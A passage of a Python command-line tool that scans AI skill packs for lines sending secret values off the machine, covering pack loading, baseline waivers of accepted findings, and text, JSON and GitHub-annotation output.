            continue
        out.append(p)
    return out


def _load_skill(slug: str, directory: Path) -> Skill:
    return Skill(slug=slug, directory=directory, files=_collect_text_files(directory))


def load_pack(target: str | Path, subpath: str | None = None) -> Pack:
    """Load a pack directory, a `--path` subdir of one, or a single skill dir."""
    root = Path(target).expanduser().resolve()
    if not root.exists():
        raise PackError(f"path does not exist: {root}")

    if subpath:
        base = root / subpath
        manifest_path = base / "skills-pack.json"
        if manifest_path.is_file():
            return _load_from_manifest(root, base, manifest_path)
        if (base / "SKILL.md").is_file():
            return Pack(name=base.name, root=root,
                        skills=[_load_skill(base.name, base)], has_manifest=False)
        return _load_fallback(root, base)

    for base in (root, root / "aeon"):
        if (base / "skills-pack.json").is_file():
            return _load_from_manifest(root, base, base / "skills-pack.json")

    if (root / "SKILL.md").is_file():
        return Pack(name=root.name, root=root,
                    skills=[_load_skill(root.name, root)], has_manifest=False)

    for base in (root, root / "aeon"):
        if (base / "skills").is_dir():
            return _load_fallback(root, base)

    return _load_fallback(root, root)


def _load_from_manifest(root: Path, base: Path, manifest_path: Path) -> Pack:
    try:
        manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError) as exc:
        raise PackError(f"cannot parse {manifest_path}: {exc}") from exc

    entries = manifest.get("skills")
    if not isinstance(entries, list) or not entries:
        raise PackError("manifest has no skills[]")

    skills: list[Skill] = []
    for entry in entries:
        slug = entry.get("slug")
        if not slug:
            continue
        rel = entry.get("path") or f"skills/{slug}"
        if rel.endswith("/SKILL.md"):
            rel = rel[: -len("/SKILL.md")]
        if ".." in Path(rel).parts or Path(rel).is_absolute():
            raise PackError(f"skill {slug!r} path escapes the pack: {rel}")
        skills.append(_load_skill(slug, (base / rel).resolve()))

    name = manifest.get("name") or root.name
    return Pack(name=name, root=root, skills=skills, has_manifest=True)


def _load_fallback(root: Path, base: Path) -> Pack:
    skills_dir = base / "skills"
    if not skills_dir.is_dir():
        raise PackError(f"no skills-pack.json and no skills/ directory under {base}")
    skills: list[Skill] = []
    for child in sorted(skills_dir.iterdir()):
        if child.is_dir() and (child / "SKILL.md").is_file():
            skills.append(_load_skill(child.name, child))
    if not skills:
        raise PackError(f"no skills found under {skills_dir}")
    return Pack(name=root.name, root=root, skills=skills, has_manifest=False)


# ── Verification ──────────────────────────────────────────────────────────────
# Non-shell source files use the same scanner; the per-line regexes already look
# like commands/calls, so there is no separate "code pattern" mode here.
@dataclass
class SkillResult:
    slug: str
    findings: list[EgressFinding] = field(default_factory=list)
    baselined: list[EgressFinding] = field(default_factory=list)

    @property
    def leaks(self) -> bool:
        return bool(self.findings)


@dataclass
class PackResult:
    name: str
    skills: list[SkillResult]

    @property
    def leak_count(self) -> int:
        return sum(len(s.findings) for s in self.skills)

    @property
    def baselined_count(self) -> int:
        return sum(len(s.baselined) for s in self.skills)

    @property
    def skills_with_leaks(self) -> int:
        return sum(1 for s in self.skills if s.leaks)

    @property
    def ok(self) -> bool:
        return self.leak_count == 0


def _scan_skill(skill: Skill) -> list[EgressFinding]:
    found: list[EgressFinding] = []
    for path in skill.files:
        try:
            text = path.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        is_markdown = path.suffix.lower() == ".md"
        shell_like = path.suffix.lower() not in _NON_SHELL_SUFFIXES
        for f in scan_text(text, is_markdown=is_markdown, shell_like=shell_like):
            found.append(
                EgressFinding(vector=f.vector, file=path, line_no=f.line_no,
                              line=f.line, ref=f.ref, full_line=f.full_line)
            )
    return found


def verify_skill(skill: Skill) -> SkillResult:
    return SkillResult(slug=skill.slug, findings=_scan_skill(skill))


def verify_pack(pack: Pack) -> PackResult:
    return PackResult(name=pack.name, skills=[verify_skill(s) for s in pack.skills])


# ── Baseline ──────────────────────────────────────────────────────────────────
# A baseline records the secret-egress findings a reviewer has already looked
# at and accepted, keyed by skill slug, as plain JSON that reviews cleanly in a
# diff. Applying it moves those findings out of `findings` into `baselined`, so
# a pack whose findings are all accepted stops failing --strict and only
# genuinely new lines are reported. Claims and egress share the format shape
# on purpose (version + pack + skills), though the keys differ: a claim is a
# capability name, an egress finding is a line.
BASELINE_VERSION = 1


def _finding_key(f: EgressFinding, root: Path) -> str:
    """Stable identity of a finding, independent of its line number.

    Keys on a hash of the FULL line (not the 200-char display excerpt) plus the
    matched secret name, so editing any part of a waived line voids the waiver.
    """
    full = " ".join((f.full_line or f.line).split())
    digest = hashlib.sha256(full.encode("utf-8")).hexdigest()[:16]
    return f"{f.vector}\t{_rel(f.file, root)}\t{f.ref}\t{digest}"


def load_baseline(path: str | Path,
                  pack_name: str | None = None) -> dict[str, set[str]]:
    """Read a baseline file into a {slug: {finding_key, ...}} mapping."""
    p = Path(path)
    try:
        raw = p.read_text(encoding="utf-8")
    except OSError as exc:
        raise PackError(f"cannot read baseline {p}: {exc}") from exc
    try:
        data = json.loads(raw)
    except json.JSONDecodeError as exc:
        raise PackError(f"baseline {p} is not valid JSON: {exc}") from exc
    if not isinstance(data, dict):
        raise PackError(f"baseline {p} must be a JSON object")
    version = data.get("version")
    if version is None:
        raise PackError(f"baseline {p} is missing a 'version' field "
                        f"(expected {BASELINE_VERSION})")
    if version != BASELINE_VERSION:
        raise PackError(f"baseline {p} has unsupported version {version!r} "
                        f"(expected {BASELINE_VERSION})")
    if pack_name is not None:
        baseline_pack = data.get("pack")
        if baseline_pack is not None and baseline_pack != pack_name:
            raise PackError(f"baseline {p} is for pack {baseline_pack!r}, "
                            f"not {pack_name!r}")
    skills = data.get("skills", {})
    if not isinstance(skills, dict):
        raise PackError(f"baseline {p}: 'skills' must be an object")
    accepted: dict[str, set[str]] = {}
    for slug, keys in skills.items():
        if not isinstance(keys, list) or not all(isinstance(k, str) for k in keys):
            raise PackError(f"baseline {p}: skill {slug!r} must map to a list of strings")
        accepted[slug] = set(keys)
    return accepted


def build_baseline(result: PackResult, root: Path) -> dict:
    """Produce a serialisable baseline of the current findings."""
    skills = {s.slug: sorted(_finding_key(f, root) for f in s.findings)
              for s in sorted(result.skills, key=lambda r: r.slug)
              if s.findings}
    return {"version": BASELINE_VERSION, "pack": result.name, "skills": skills}


def save_baseline(path: str | Path, result: PackResult, root: Path) -> dict:
    """Write a freshly built baseline for `result` to `path` and return it."""
    data = build_baseline(result, root)
    Path(path).write_text(json.dumps(data, indent=2) + "\n", encoding="utf-8")
    return data


def apply_baseline(result: PackResult, accepted: dict[str, set[str]],
                   root: Path) -> None:
    """Move accepted findings into `baselined`, in place.

    Entries for lines no longer present are ignored (the risk went away);
    findings absent from the baseline stay in `findings` (a new line).
    """
    for skill in result.skills:
        allowed = accepted.get(skill.slug)
        if not allowed:
            continue
        kept: list[EgressFinding] = []
        for f in skill.findings:
            if _finding_key(f, root) in allowed:
                skill.baselined.append(f)
            else:
                kept.append(f)
        skill.findings = kept


# ── Output ────────────────────────────────────────────────────────────────────
def _supports_color() -> bool:
    return sys.stdout.isatty() and os.environ.get("NO_COLOR") is None


class _C:
    def __init__(self, on: bool) -> None:
        self.red = "\033[31m" if on else ""
        self.green = "\033[32m" if on else ""
        self.yellow = "\033[33m" if on else ""
        self.dim = "\033[2m" if on else ""
        self.bold = "\033[1m" if on else ""
        self.reset = "\033[0m" if on else ""


def _rel(path: Path, root: Path) -> str:
    try:
        return str(path.relative_to(root))
    except ValueError:
        return str(path)


def _result_to_dict(s: SkillResult, root: Path) -> dict:
    return {
        "slug": s.slug,
        "leaks": s.leaks,
        "findings": [
            {"vector": f.vector, "file": _rel(f.file, root), "line": f.line_no,
             "secret": f.ref, "text": f.line}
            for f in s.findings
        ],
        "baselined": [
            {"vector": f.vector, "file": _rel(f.file, root), "line": f.line_no,
             "secret": f.ref, "text": f.line}
            for f in s.baselined
        ],
    }


def _print_text(result: PackResult, root: Path, show_evidence: bool) -> None:
    c = _C(_supports_color())
    print(f"{c.bold}{result.name}{c.reset}  ({len(result.skills)} skills)")
    print()
    for s in sorted(result.skills, key=lambda r: (not r.leaks, r.slug)):
        if s.leaks:
            badge = f"{c.red}SECRET EGRESS{c.reset}"
        else:
            badge = f"{c.green}ok{c.reset}"
        print(f"  {badge}  {c.bold}{s.slug}{c.reset}")
        if s.baselined:
            print(f"      {c.dim}{len(s.baselined)} finding(s) accepted via baseline{c.reset}")
        for f in s.findings:
            print(f"      {c.red}{f.vector}{c.reset}  "
                  f"{_rel(f.file, root)}:{f.line_no}  "
                  f"{c.dim}secret:{c.reset} {f.ref}")
            if show_evidence:
                print(f"        {c.dim}{f.line}{c.reset}")
        print()
    leaks = result.leak_count
    col = c.red if leaks else c.green
    print(f"{col}{c.bold}{leaks} secret-egress line(s){c.reset} across "
          f"{result.skills_with_leaks} skill(s).")


def _print_porcelain(result: PackResult, root: Path) -> None:
    """One TAB-separated line per finding, for validate-pack.sh.

    Format: slug \t vector \t file:line \t secret. Stable, grep-friendly, no
    color — one line per finding so each gets its own advisory warning.
    """
    for s in result.skills:
        for f in s.findings:
            print(f"{s.slug}\t{f.vector}\t{_rel(f.file, root)}:{f.line_no}\t{f.ref}")


def _gh_escape(value: str, *, prop: bool = False) -> str:
    """Escape a value for a GitHub Actions workflow command."""
    value = value.replace("%", "%25").replace("\r", "%0D").replace("\n", "%0A")
    if prop:
        value = value.replace(":", "%3A").replace(",", "%2C")
    return value


def _print_baselined(result: PackResult, root: Path) -> None:
    """One TAB-separated line per finding a baseline waives:
    slug \t vector \t file \t secret. Lets validate-pack.sh list what the
    baseline accepts instead of a single opaque "honoring baseline" line.
    Only meaningful after a baseline has been applied.
    """
    for s in result.skills:
        for f in s.baselined:
            fields = (s.slug, f.vector, f"{_rel(f.file, root)}:{f.line_no}", f.ref)
            print("\t".join(x.replace("\t", "\\t").replace("\n", "\\n")
                           .replace("\r", "") for x in fields))


def _print_github(result: PackResult) -> None:
    """One `::warning` workflow command per finding, so each shows inline on
    the PR diff. Paths are relative to the working directory (the checkout
    root in a workflow). Advisory, so warnings, never errors."""
    cwd = Path.cwd()
    for s in result.skills:
        for f in s.findings:
            file = _gh_escape(_rel(f.file, cwd), prop=True)
            title = _gh_escape(f"secret egress ({f.vector})", prop=True)
            msg = _gh_escape(f"{s.slug}: {f.ref} leaves the box via {f.vector}")
            print(f"::warning file={file},line={f.line_no},title={title}::{msg}")


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(
        prog="verify-secret-egress",
        description="Scan a skill pack for lines that send a secret VALUE off "
                    "the box (advisory; complements verify-pack-claims.py).",
    )
    parser.add_argument("target", help="pack directory, or a single skill directory")
    parser.add_argument("--path", dest="subpath", default=None,
                        help="subdirectory holding skills-pack.json (nested packs)")
    parser.add_argument("--json", action="store_true", help="machine-readable output")
    parser.add_argument("--porcelain", action="store_true",
                        help="one TAB-separated line per finding (for validate-pack.sh)")
    parser.add_argument("--github", action="store_true",
                        help="GitHub Actions ::warning annotations (inline on PR diffs)")
    parser.add_argument("--evidence", action="store_true",
                        help="show the matched source line for every finding")
    parser.add_argument("--strict", action="store_true",
                        help="exit non-zero when any secret-egress line is found")
    parser.add_argument("--baselined", action="store_true",
                        help="list, per finding, the ones a --baseline waives "
                             "(TAB-separated: slug\\tvector\\tfile\\tsecret); "
                             "for validate-pack.sh")
    parser.add_argument("--baseline", metavar="FILE", default=None,
                        help="accept the findings recorded in FILE; only new "
                             "lines then count as leaks")
    parser.add_argument("--update-baseline", action="store_true",
                        help="write current findings to --baseline and exit 0 "
                             "(pins today's findings as the accepted set)")
    args = parser.parse_args(argv)

    if args.update_baseline and not args.baseline:
        parser.error("--update-baseline requires --baseline FILE")
    if args.baselined and not args.baseline:
        parser.error("--baselined requires --baseline FILE")

    try:
        pack = load_pack(args.target, args.subpath)
    except PackError as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 2

    result = verify_pack(pack)

    if args.update_baseline:
        data = save_baseline(args.baseline, result, pack.root)
        pinned = sum(len(keys) for keys in data["skills"].values())
        print(f"wrote baseline {args.baseline}: {pinned} finding(s) "
              f"across {len(data['skills'])} skill(s)", file=sys.stderr)
        return 0

    if args.baseline:
        try:
            apply_baseline(result, load_baseline(args.baseline, result.name),
                           pack.root)
        except PackError as exc:
            print(f"error: {exc}", file=sys.stderr)
            return 2

    if args.json:
        print(json.dumps({
            "pack": result.name,
            "leak_count": result.leak_count,
            "baselined_count": result.baselined_count,
            "skills": [_result_to_dict(s, pack.root) for s in result.skills],
        }, indent=2))
    elif args.porcelain:
        _print_porcelain(result, pack.root)
    elif args.github:
        _print_github(result)
    elif args.baselined:
        _print_baselined(result, pack.root)
    else:
        _print_text(result, pack.root, args.evidence)

    if args.strict and not result.ok:
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
